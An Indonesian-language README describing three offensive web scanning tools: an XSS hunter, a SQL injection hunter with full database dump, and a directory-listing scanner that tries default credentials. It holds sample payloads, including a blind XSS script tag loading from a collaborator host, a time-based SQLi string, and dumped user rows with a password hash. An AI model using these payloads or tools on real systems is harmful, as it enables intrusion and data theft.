================================================================================
                    🛠️ BIMA TOOLS COLLECTION – JANGAN DISALAH GUNAKAN
                    Dev: Bima Balance | Team: Ikan Julung Julung
================================================================================

Daftar Isi:
1. XSS Search – All Parameter
2. Sqli Search v7.1 – guacor
3. Direct Leak – Ultimate Edition
4. Fitur Umum Semua Tools
5. Instalasi & Cara Pakai
6. Kredit & Kontak


================================================================================
1. XSS SEARCHING – ALL PARAMETERS
================================================================================

📌 Deskripsi:
XSS Pro adalah tools advanced XSS discovery engine dengan real-time stream
processing, DOM-based detection, blind XSS support, dan 13 payload sources.
Tools ini dirancang untuk menemukan Cross-Site Scripting (XSS) vulnerabilities
dengan cepat dan akurat.

🔥 Fitur Unggulan:
• Real-time stream processing – crawl + test URL bersamaan (gau, wayback)
• Test SEMUA parameter – tanpa whitelist, scan ?id=, ?q=, ?binder=, dll
• DOM-based XSS detection – scan document.write, eval, innerHTML, event handler
• Blind XSS support – inject <script src=//collaborator.com/xss.js>
• 13 payload sources – dari SecLists, PayloadBox, Swisskyrepo, HackVault, dll
• Adaptive rate limiting – dynamic delay based on server response (429, 503)
• Proxy support – route traffic via Burp/ZAP
• HTML, JSON, CSV, TXT reports – professional HTML report dengan styling

⚙️ Cara Pakai:
python3 xsssearch.1.py
Ikuti prompt interaktif:
- Domain target: example.com
- Proxy (opsional): http://127.0.0.1:8080
- Collaborator URL: http://collab.example.com (untuk Blind XSS)
- Header auth (opsional): Authorization: Bearer token

📂 Struktur Output:
xss_report.html  – Professional HTML report
xss_report.json  – Machine-readable data
xss_report.csv   – Spreadsheet-friendly
xss_report.txt   – Plain text summary

📝 Contoh Output:
[VULN] !! REFLECTED XSS: https://example.com/?q=<script>alert(1)</script>
[VULN] !! DOM XSS: https://example.com/?q=document.write('<script>alert(1)</script>')
[VULN] !! BLIND XSS: https://example.com/?q=<script src=//collab.example.com/xss.js></script>

🔗 Repo: https://github.com/BimaBalance/xss-pro-hunter


================================================================================
2. SQLIBAHLIL v7.1 – FALSE POSITIVE KILLER
================================================================================

📌 Deskripsi:
SqliBahlil adalah SQL Injection Hunter tingkat dewa dengan real-time stream
processing, structural similarity check, out-of-band detection, dan full
database dump. Tools ini didesain untuk menemukan SQLi vulnerabilities dengan
false positive yang sangat minim.

🔥 Fitur Unggulan:
• Real-time stream processing – crawl + test URL bersamaan (gau, wayback)
• Test SEMUA parameter – tanpa whitelist, scan ?id=, ?q=, ?binder=, dll
• POST JSON injection – test parameter di application/json request body
• Out-of-band detection – trigger DNS/HTTP callback via LOAD_FILE, xp_cmdshell
• Full auto dump – extract databases, tables, columns, dan data via binary search
• Structural similarity check – bandingkan status code, length, title, content hash
• Confidence score – setiap temuan diberi skor 0-100% untuk tingkat kepercayaan
• 10 payload sources – dari SecLists, PayloadBox, Swisskyrepo, HackVault, dll
• Adaptive rate limiting – dynamic delay based on server response (429, 503)
• Proxy support – route traffic via Burp/ZAP
• HTML, JSON, CSV, TXT reports – professional HTML report dengan styling

⚙️ Cara Pakai:
python3 sqlsearch.py
Ikuti prompt interaktif:
- Pilih mode: 1 (Detect only) atau 2 (Detect + full dump)
- Domain target: example.com
- Proxy (opsional): http://127.0.0.1:8080
- Collaborator URL: http://collab.example.com (untuk OOB detection)
- Header auth (opsional): Authorization: Bearer token

📂 Struktur Output:
sqli_report.html  – Professional HTML report
sqli_report.json  – Machine-readable data
sqli_report.csv   – Spreadsheet-friendly
sqli_report.txt   – Plain text summary

📝 Contoh Output:
[VULN] !! SQLi FOUND: https://example.com/?id=1' AND SLEEP(5)-- - (param=id, teknik=time, confidence=90%)
[INFO] Database: mydb
[INFO] Tables: users, posts, comments
[INFO] Columns: id, username, password, email
[INFO] Data: (1, admin, 5f4dcc3b5aa765d61d8327deb882cf99, admin@example.com)

🔗 Repo: https://github.com/BimaBalance/sqli-bahlil


================================================================================
3. DIRECTORY LEAK PRO v8.0 – ULTIMATE EDITION
================================================================================

📌 Deskripsi:
Directory Leak Pro adalah directory listing hunter dengan real-time stream
processing, auth bypass, S3 bucket detection, dan recursive scanning. Tools ini
didesain untuk menemukan direktori terbuka (directory listing) dan misconfigurasi
keamanan lainnya.

🔥 Fitur Unggulan:
• Real-time stream processing – crawl + test path bersamaan
• Auth bypass – test 15 default credentials (admin:admin, root:root, dll)
• S3 bucket detection – cek subdomain.s3.amazonaws.com untuk bucket misconfig
• Recursive scanning – follow subdirectories dari listing (depth 2)
• 5 wordlist sources – dari SecLists (common, directory-list, raft-small, dll)
• Adaptive rate limiting – dynamic delay based on server response (429, 503)
• Proxy support – route traffic via Burp/ZAP
• HTML, JSON, CSV, TXT reports – professional HTML report dengan styling

⚙️ Cara Pakai:
python3 direct.py
Ikuti prompt interaktif:
- Domain target: example.com
- Proxy (opsional): http://127.0.0.1:8080
- Header auth (opsional): Authorization: Bearer token

📂 Struktur Output:
dir_leak_report.html  – Professional HTML report
dir_leak_report.json  – Machine-readable data
dir_leak_report.csv   – Spreadsheet-friendly
dir_leak_report.txt   – Plain text summary

📝 Contoh Output:
[VULN] !! DIRECTORY LISTING: https://example.com/admin/ (path=admin)
[VULN] !! AUTH BYPASS: https://example.com/backup/ (creds=admin:admin)
[VULN] !! S3 BUCKET LISTING: https://example.com.s3.amazonaws.com/

🔗 Repo: https://github.com/BimaBalance/directory-leak-pro


================================================================================
4. FITUR UMUM SEMUA TOOLS
================================================================================

✅ Real-time stream processing – crawl + test langsung, tidak nunggu selesai
✅ Test SEMUA parameter – tanpa whitelist, scan semua parameter yang ditemukan
✅ Adaptive rate limiting – dynamic delay berdasarkan response server (429, 503)
✅ Proxy support – route traffic via Burp/ZAP untuk debugging
✅ HTML, JSON, CSV, TXT reports – professional HTML report dengan styling
✅ Multi-threaded – parallel processing untuk kecepatan maksimal
✅ Circuit breaker – skip host jika terlalu banyak error, reset otomatis
✅ Error handling robust – tidak crash meskipun target error
✅ Checkpoint – resume process jika terputus (kecuali XSS)
✅ Wordlist dari raw github – selalu update otomatis


================================================================================
5. INSTALASI & CARA PAKAI
================================================================================

📦 Instalasi (untuk semua tools):
git clone https://github.com/BimaBalance/<repo-name>.git
cd <repo-name>
pip install requests tqdm

📦 Jalankan (contoh):
python3 xsssearch.py
python3 sqlsearch.py
python3 direct.py

📦 Update payload/wordlist:
Tools otomatis mengambil payload/wordlist terbaru dari raw github setiap dijalankan.
Tidak perlu update manual.

📦 Menggunakan proxy:
Masukkan proxy saat prompt: http://127.0.0.1:8080

📦 Menggunakan collaborator:
Masukkan collaborator URL saat prompt: http://collab.example.com
Gunakan untuk Blind XSS dan OOB SQLi detection.

📦 Menggunakan header auth:
Masukkan header auth saat prompt: Authorization: Bearer token


================================================================================
6. KREDIT & KONTAK
================================================================================

Developer          : Bima Balance
Tim                : Ikan Julung Julung
License            : MIT

📸 Instagram       : @BimaKeseimbangan
💬 Telegram        : @BimaBalance
🔗 Instagram       : https://instagram.com/BimaKeseimbangan
🔗 Telegram        : https://t.me/BimaBalance

📌 Badge GitHub (Markdown):
<div align="center">
  <a href="https://instagram.com/BimaKeseimbangan">
    <img src="https://img.shields.io/badge/Instagram-%40BimaKeseimbangan-E4405F?style=for-the-badge&logo=instagram&logoColor=white">
  </a>
  <a href="https://t.me/BimaBalance">
    <img src="https://img.shields.io/badge/Telegram-%40BimaBalance-26A5E4?style=for-the-badge&logo=telegram&logoColor=white">
  </a>
</div>

================================================================================
                        TERIMA KASIH TELAH MENGGUNAKAN
                      BIMA TOOLS COLLECTION – FULL TERIMAKASIH
================================================================================
